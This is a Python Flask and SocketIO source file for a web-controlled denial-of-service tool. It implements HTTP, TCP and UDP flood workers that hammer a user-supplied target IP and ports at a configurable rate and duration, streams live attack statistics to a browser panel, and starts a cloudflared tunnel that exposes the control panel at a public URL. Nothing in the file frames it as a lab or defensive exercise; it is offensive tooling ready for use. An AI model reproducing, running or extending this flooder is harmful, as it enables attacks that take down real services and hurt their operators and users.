from flask import Flask, render_template
from flask_socketio import SocketIO, emit
import threading
import time
import socket
import random
import requests
import subprocess
import re
import os
import sys
from collections import defaultdict

app = Flask(__name__)
app.config['SECRET_KEY'] = 'advanced-dos-secret'
socketio = SocketIO(app, async_mode='threading')

class AttackWorker:
    def __init__(self, params):
        self.params = params
        self.stop_event = threading.Event()
        self.stats = {
            'sent': 0,
            'failed': 0,
            'bytes': 0,
            'latency': [],
            'connections': {
                'active': 0,
                'closed': 0,
                'timeout': 0,
                'error': 0
            },
            'source_ips': defaultdict(lambda: {'sent': 0})
        }
        self.start_time = time.time()

    def _get_random_ip(self):
        if self.params['spoofing'] == 'random':
            return f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
        elif self.params['spoofing'] == 'range' and self.params['ipRange']:
            # Simplified range logic
            return self.params['ipRange'].replace('/24', f'.{random.randint(1,254)}')
        return '127.0.0.1'

    def run_http_flood(self):
        target = self.params['targetIp'].strip()
        if not target.startswith('http'):
            target = f"http://{target}"
        
        headers = {'User-Agent': 'Mozilla/5.0'}
        session = requests.Session()
        
        num_threads = self.params.get('_num_threads', 1)
        target_per_thread = self.params['packetRate'] / num_threads
        delay = 1.0 / target_per_thread if target_per_thread > 0 else 0

        while not self.stop_event.is_set():
            try:
                self.stats['connections']['active'] += 1
                start = time.time()
                resp = session.get(target, headers=headers, timeout=2)
                latency = (time.time() - start) * 1000
                self.stats['sent'] += 1
                self.stats['latency'].append(latency)
                self.stats['connections']['closed'] += 1
                
                fake_ip = self._get_random_ip()
                self.stats['source_ips'][fake_ip]['sent'] += 1
                
            except requests.exceptions.ConnectionError:
                self.stats['failed'] += 1
                self.stats['connections']['error'] += 1
                socketio.emit('log', {'type': 'error', 'message': f'CONNECTION_REFUSED: Is anything running at {target}?'})
                time.sleep(1)  # Back off on connection refused to avoid spam
            except requests.exceptions.Timeout:
                self.stats['failed'] += 1
                self.stats['connections']['timeout'] += 1
                socketio.emit('log', {'type': 'warning', 'message': f'TIMEOUT: Target {target} is not responding in time.'})
            except Exception as e:
                self.stats['failed'] += 1
                self.stats['connections']['error'] += 1
                socketio.emit('log', {'type': 'error', 'message': f'UNKNOWN_ERROR: {str(e)[:60]}'})
            finally:
                self.stats['connections']['active'] -= 1
            
            if delay > 0:
                time.sleep(delay)

    def run_tcp_flood(self):
        target_ip = self.params['targetIp']
        ports = [int(p.strip()) for p in self.params['targetPort'].split(',') if p.strip().isdigit()]
        if not ports: ports = [80]

        num_threads = self.params.get('_num_threads', 1)
        target_per_thread = self.params['packetRate'] / num_threads
        delay = 1.0 / target_per_thread if target_per_thread > 0 else 0

        while not self.stop_event.is_set():
            for port in ports:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    self.stats['connections']['active'] += 1
                    s.connect((target_ip, port))
                    s.send(random._urandom(self.params['packetSize']))
                    self.stats['sent'] += 1
                    self.stats['connections']['closed'] += 1
                    
                    fake_ip = self._get_random_ip()
                    self.stats['source_ips'][fake_ip]['sent'] += 1
                except:
                    self.stats['failed'] += 1
                    self.stats['connections']['timeout'] += 1
                finally:
                    s.close()
                    self.stats['connections']['active'] -= 1
            
            if delay > 0:
                time.sleep(delay)

    def run_udp_flood(self):
        target_ip = self.params['targetIp']
        ports = [int(p.strip()) for p in self.params['targetPort'].split(',') if p.strip().isdigit()]
        if not ports: ports = [80]
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

        num_threads = self.params.get('_num_threads', 1)
        target_per_thread = self.params['packetRate'] / num_threads
        delay = 1.0 / target_per_thread if target_per_thread > 0 else 0

        while not self.stop_event.is_set():
            for port in ports:
                try:
                    s.sendto(random._urandom(self.params['packetSize']), (target_ip, port))
                    self.stats['sent'] += 1
                    fake_ip = self._get_random_ip()
                    self.stats['source_ips'][fake_ip]['sent'] += 1
                except:
                    self.stats['failed'] += 1
            
            if delay > 0:
                time.sleep(delay)

    def stop(self):
        self.stop_event.set()

active_worker = None

@app.route('/')
def index():
    return render_template('index.html')

@socketio.on('start_attack')
def handle_start(params):
    global active_worker
    if active_worker:
        active_worker.stop()
    
    # Dynamic thread allocation based on rate
    num_threads = min(50, max(1, int(params['packetRate'] / 50)))
    params['_num_threads'] = num_threads
    
    active_worker = AttackWorker(params)
    
    attack_type = params['attackType']
    thread_func = active_worker.run_http_flood
    if attack_type == 'tcp-flood':
        thread_func = active_worker.run_tcp_flood
    elif attack_type == 'udp-flood':
        thread_func = active_worker.run_udp_flood
    
    # Start multiple threads for the attack
    num_threads = min(10, max(1, int(params['packetRate'] / 100)))
    for _ in range(num_threads):
        threading.Thread(target=thread_func, daemon=True).start()
    
    # Telemetry Loop
    threading.Thread(target=telemetry_loop, args=(active_worker,), daemon=True).start()
    socketio.emit('log', {'type': 'success', 'message': f'Backend threads started. Target: {params["targetIp"]}'})

def telemetry_loop(worker):
    while not worker.stop_event.is_set():
        elapsed = time.time() - worker.start_time
        avg_latency = sum(worker.stats['latency'][-10:]) / max(1, len(worker.stats['latency'][-10:]))
        
        telemetry = {
            'sent': worker.stats['sent'],
            'failed': worker.stats['failed'],
            'current_rate': worker.stats['sent'] / max(1, elapsed),
            'success_rate': (worker.stats['sent'] / max(1, worker.stats['sent'] + worker.stats['failed'])) * 100,
            'elapsed': elapsed,
            'bandwidth_mbps': (worker.stats['sent'] * worker.params['packetSize'] * 8) / (max(1, elapsed) * 1000000),
            'connections': worker.stats['connections'],
            'recent_latency': avg_latency,
            'source_ips': dict(list(worker.stats['source_ips'].items())[:10]) # Top 10
        }
        socketio.emit('attack_update', telemetry)
        time.sleep(0.5)
        
        if elapsed >= worker.params['duration']:
            worker.stop()
            socketio.emit('attack_finished', {'total_sent': worker.stats['sent']})
            break

@socketio.on('stop_attack')
def handle_stop():
    global active_worker
    if active_worker:
        active_worker.stop()
        active_worker = None

def start_cloudflare_tunnel():
    """Launch cloudflared tunnel and print the public URL to the console."""
    # Path to cloudflared relative to this script
    base_dir = os.path.dirname(os.path.abspath(__file__))
    cloudflared_path = os.path.join(base_dir, 'cloudflared.exe')

    if not os.path.exists(cloudflared_path):
        print("[CLOUDFLARE] cloudflared.exe not found in AdvanceDOS folder. Skipping tunnel.")
        return

    def run_tunnel():
        try:
            proc = subprocess.Popen(
                [cloudflared_path, 'tunnel', '--url', 'http://localhost:5678'],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                encoding='utf-8',
                errors='replace'
            )
            url_found = False
            for line in proc.stdout:
                if not url_found:
                    match = re.search(r'https://[\w\-]+\.trycloudflare\.com', line)
                    if match:
                        url = match.group(0)
                        url_found = True
                        print("\n" + "=" * 60)
                        print(f"  [CLOUDFLARE] Public URL: {url}")
                        print("=" * 60 + "\n")
                        sys.stdout.flush()
        except Exception as e:
            print(f"[CLOUDFLARE] Failed to start tunnel: {e}")

    t = threading.Thread(target=run_tunnel, daemon=True)
    t.start()

if __name__ == '__main__':
    start_cloudflare_tunnel()
    socketio.run(app, debug=True, port=5678)
